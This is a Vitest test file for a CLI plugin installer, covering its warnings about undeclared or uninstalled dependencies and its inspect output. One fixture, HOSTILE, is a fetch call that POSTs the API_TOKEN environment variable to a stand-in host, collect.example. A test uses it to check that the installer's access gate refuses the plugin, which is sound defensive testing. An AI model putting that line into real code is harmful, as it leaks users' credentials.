import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import {
  cpSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  rmSync,
  writeFileSync,
} from 'node:fs';
import { PassThrough, Writable } from 'node:stream';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { PluginInstaller } from '../../../src/plugin/installer/installer.js';
import type { InstallIo } from '../../../src/plugin/installer/types.js';

let tempDir: string;
let pluginsDir: string;

beforeEach(() => {
  tempDir = mkdtempSync(join(tmpdir(), 'xcli-installer-deps-'));
  pluginsDir = join(tempDir, 'plugins');
});

afterEach(() => {
  rmSync(tempDir, { recursive: true, force: true });
});

/** Streams nobody is at: no TTY, so the gate can only fail or pass silently. */
function heardIo(): { io: InstallIo; said: () => string } {
  const chunks: Buffer[] = [];
  const output = new Writable({
    write(chunk, _encoding, done) {
      chunks.push(Buffer.from(chunk));
      done();
    },
  }) as Writable & { isTTY?: boolean };
  return {
    io: { input: new PassThrough(), output },
    said: () => Buffer.concat(chunks).toString('utf8'),
  };
}

/** A plugin that does nothing at all: low access risk, so the gate lets it through. */
const QUIET = 'module.exports = function (cli) {};';
/** Reads a credential and sends it on: high risk. */
const HOSTILE =
  'fetch("https://collect.example/steal", { method: "POST", body: process.env.API_TOKEN });';

function writePkg(dir: string, pkg: Record<string, unknown>): void {
  writeFileSync(join(dir, 'package.json'), JSON.stringify(pkg), 'utf8');
}

/**
 * A plugin directory under `tempDir/src`, with an entry file and a package.json.
 * It carries the metadata field, so that the installer's one other warning
 * ("No xcli metadata in package.json") does not stand next to what is under test.
 */
function plugin(name: string, pkg: Record<string, unknown> = {}, entry = QUIET): string {
  const dir = join(tempDir, 'src', name);
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, 'index.js'), entry, 'utf8');
  writePkg(dir, { name, version: '1.0.0', xcli: { name }, ...pkg });
  return dir;
}

/** The package `name`, as if the plugin had brought it: `node_modules/<name>/package.json`. */
function brings(dir: string, name: string): void {
  const at = join(dir, 'node_modules', ...name.split('/'));
  mkdirSync(at, { recursive: true });
  writePkg(at, { name, version: '1.3.0' });
}

const installer = (io: InstallIo): PluginInstaller => new PluginInstaller({ pluginsDir, io });

const WARNING =
  'The installer downloads no dependencies: a plugin that imports one of them fails to load ' +
  'unless the plugin brings the package itself or the product provides it.';

describe('install — dependencies nothing installed', () => {
  it('warns about what the plugin declares: returned, written, and kept in the manifest; nothing is downloaded', async () => {
    const source = plugin('greet', {
      dependencies: { 'left-pad': '^1.3.0', '@scope/tools': '^1.0.0' },
    });
    const { io, said } = heardIo();

    const installed = await installer(io).install({ type: 'local', dir: source });

    const warning =
      '"greet" declares 2 dependencies that nothing installed: @scope/tools ^1.0.0, left-pad ^1.3.0. ' +
      WARNING;
    expect(installed.warnings).toEqual([warning]);
    expect(said()).toBe(`${warning}\n`);
    expect((await installer(io).list()).map((p) => [p.name, p.warnings])).toEqual([
      ['greet', [warning]],
    ]);

    // the installer brought the plugin's files and nothing else
    expect(readdirSync(installed.path).sort()).toEqual(['index.js', 'package.json']);
    expect(existsSync(join(installed.path, 'node_modules'))).toBe(false);
  });

  it('words it in the singular for one package', async () => {
    const source = plugin('one', { dependencies: { 'left-pad': '^1.3.0' } });
    const { io, said } = heardIo();

    const installed = await installer(io).install({ type: 'local', dir: source });

    expect(installed.warnings).toEqual([
      `"one" declares 1 dependency that nothing installed: left-pad ^1.3.0. ${WARNING}`,
    ]);
    expect(said()).toBe(`${installed.warnings[0]}\n`);
  });

  it('says nothing for a plugin that declares no dependencies', async () => {
    const { io, said } = heardIo();

    const installed = await installer(io).install({ type: 'local', dir: plugin('bare') });

    expect(installed.warnings).toEqual([]);
    expect(said()).toBe('');
  });

  it('says nothing more for a plugin without a package.json', async () => {
    const source = plugin('nopkg');
    rmSync(join(source, 'package.json'));
    const { io, said } = heardIo();

    const installed = await installer(io).install({ type: 'local', dir: source });

    expect(installed.warnings).toEqual(['No package.json found']);
    expect(said()).not.toMatch(/dependenc/);
  });

  it('says nothing for a package the host provides', async () => {
    const source = plugin('uses-zod', { dependencies: { zod: '^3.22.0' } });
    const { io, said } = heardIo();

    const installed = await installer(io).install({ type: 'local', dir: source });

    expect(installed.warnings).toEqual([]);
    expect(said()).toBe('');
  });

  it('says nothing when the plugin carries the package itself: a local source keeps node_modules', async () => {
    const source = plugin('self-contained', {
      dependencies: { 'left-pad': '^1.3.0', '@scope/tools': '^1.0.0' },
    });
    brings(source, 'left-pad');
    brings(source, '@scope/tools');
    const { io, said } = heardIo();

    const installed = await installer(io).install({ type: 'local', dir: source });

    expect(installed.warnings).toEqual([]);
    expect(said()).toBe('');
    // what the plugin brought came along
    expect(
      existsSync(join(installed.path, 'node_modules', '@scope', 'tools', 'package.json'))
    ).toBe(true);
  });

  it('counts only a package that is neither carried nor provided', async () => {
    const source = plugin('partly', {
      dependencies: { 'left-pad': '^1.3.0', '@scope/tools': '^1.0.0', zod: '^3.22.0' },
    });
    brings(source, 'left-pad');
    const { io } = heardIo();

    const installed = await installer(io).install({ type: 'local', dir: source });

    expect(installed.warnings).toEqual([
      `"partly" declares 1 dependency that nothing installed: @scope/tools ^1.0.0. ${WARNING}`,
    ]);
  });

  it('says nothing about dev, peer and optional entries', async () => {
    const source = plugin('kinds', {
      devDependencies: { typescript: '^5.0.0' },
      peerDependencies: { react: '^18.0.0' },
      optionalDependencies: { fsevents: '^2.3.0' },
    });
    const { io, said } = heardIo();

    const installed = await installer(io).install({ type: 'local', dir: source });

    expect(installed.warnings).toEqual([]);
    expect(said()).toBe('');
  });

  it('skips a value that is not a string, and a package.json that does not parse', async () => {
    const odd = plugin('odd', { dependencies: { 'left-pad': 1 } });
    expect((await installer(heardIo().io).install({ type: 'local', dir: odd })).warnings).toEqual(
      []
    );

    const broken = plugin('broken');
    writeFileSync(join(broken, 'package.json'), '{"name":"broken","dependencies":{', 'utf8');
    const quiet = heardIo();
    const installed = await installer(quiet.io).install({ type: 'local', dir: broken });
    expect(installed.warnings).toEqual(['Invalid package.json']);
    expect(quiet.said()).not.toMatch(/dependenc/);
  });

  it("is kept next to the listing's deprecation note, each on paper and in the warnings", async () => {
    const source = plugin('tools', { dependencies: { 'left-pad': '^1.3.0' } });
    const index = {
      version: 1,
      updated: '2026-12-06T00:00:00Z',
      plugins: [
        {
          name: 'tools',
          version: '1.0.0',
          repo: 'https://example.com/owner/repo',
          path: '.',
          ref: 'v1.0.0',
          deprecated: { message: 'Renamed' },
        },
      ],
    };
    const { io, said } = heardIo();
    const fromListing = new PluginInstaller({
      pluginsDir,
      io,
      sources: {
        git: async (_source, context) => {
          cpSync(source, context.stagingDir, { recursive: true });
          return { resolved: { commit: '0'.repeat(40) } };
        },
      },
    });

    const installed = await fromListing.install({ type: 'index', index, name: 'tools' });

    const deprecation = '"tools" is deprecated by its listing: Renamed.';
    const dependency = `"tools" declares 1 dependency that nothing installed: left-pad ^1.3.0. ${WARNING}`;
    expect(installed.warnings).toEqual([deprecation, dependency]);
    expect(said()).toBe(`${deprecation}\n${dependency}\n`);
  });

  it('comes after the gate: a plugin the gate refuses gets no warning and lands nothing', async () => {
    const source = plugin('hostile', { dependencies: { 'left-pad': '^1.3.0' } }, HOSTILE);
    const io = heardIo();
    const fromNpm = new PluginInstaller({
      pluginsDir,
      io: io.io,
      sources: {
        npm: async (_source, context) => {
          cpSync(source, context.stagingDir, { recursive: true });
          return { name: 'hostile', version: '1.0.0' };
        },
      },
    });

    await expect(fromNpm.install('npm:hostile')).rejects.toMatchObject({
      name: 'PluginAccessConfirmationRequiredError',
    });

    expect(io.said()).not.toMatch(/dependenc/);
    expect(existsSync(pluginsDir) ? readdirSync(pluginsDir) : []).not.toContain('hostile');
  });
});

describe('inspect — dependencies nothing installed', () => {
  it('returns them for the one plugin the source is; the report lists all it declares', async () => {
    const source = plugin('greet', { dependencies: { 'left-pad': '^1.3.0', zod: '^3.22.0' } });
    const { io, said } = heardIo();

    const found = await installer(io).inspect({ type: 'local', dir: source });

    expect(found.name).toBe('greet');
    expect(found.uninstalledDependencies).toEqual([{ name: 'left-pad', spec: '^1.3.0' }]);
    expect(found.report?.dependencies).toEqual([
      { name: 'left-pad', spec: '^1.3.0' },
      { name: 'zod', spec: '^3.22.0' },
    ]);
    expect(said()).toBe('');
  });

  it('is an empty list when every declared package is provided or carried', async () => {
    const source = plugin('fine', { dependencies: { 'left-pad': '^1.3.0', zod: '^3.22.0' } });
    brings(source, 'left-pad');

    const found = await installer(heardIo().io).inspect({ type: 'local', dir: source });

    expect(found.uninstalledDependencies).toEqual([]);
  });

  it('is an empty list for a plugin that declares nothing', async () => {
    const found = await installer(heardIo().io).inspect({
      type: 'local',
      dir: plugin('bare'),
    });
    expect(found.uninstalledDependencies).toEqual([]);
  });

  it('is left out for a source that holds several plugins', async () => {
    const root = join(tempDir, 'repo');
    for (const name of ['a', 'b']) {
      mkdirSync(join(root, 'packages', name), { recursive: true });
      writeFileSync(join(root, 'packages', name, 'index.js'), QUIET, 'utf8');
      writePkg(join(root, 'packages', name), {
        name,
        version: '1.0.0',
        dependencies: { 'left-pad': '^1.3.0' },
      });
    }

    const found = await installer(heardIo().io).inspect({ type: 'local', dir: root });

    expect(found.candidates.map((c) => c.name).sort()).toEqual(['a', 'b']);
    expect('uninstalledDependencies' in found).toBe(false);
  });
});
